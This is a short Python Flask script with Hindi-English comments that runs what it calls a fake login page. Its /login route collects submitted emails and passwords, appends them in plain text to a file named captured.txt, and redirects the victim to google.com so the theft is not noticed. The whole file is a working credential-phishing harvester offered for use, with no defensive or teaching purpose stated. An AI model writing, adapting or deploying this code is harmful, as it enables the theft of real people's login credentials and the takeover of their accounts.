from flask import Flask, render_template, request, redirect

app = Flask(__name__)

# Ye route fake login page dikhayega
@app.route('/')
def home():
    return render_template('index.html')

# Ye route data capture karega
@app.route('/login', methods=['POST'])
def login():
    username = request.form.get('email')
    password = request.form.get('password')
    
    # Data ko file mein save karna
    with open('captured.txt', 'a') as f:
        f.write(f"Email: {username} | Password: {password}\n")
    
    # Sabse important: User ko asli site par redirect karna
    return redirect("https://www.google.com")

if __name__ == '__main__':
    app.run(port=5000)
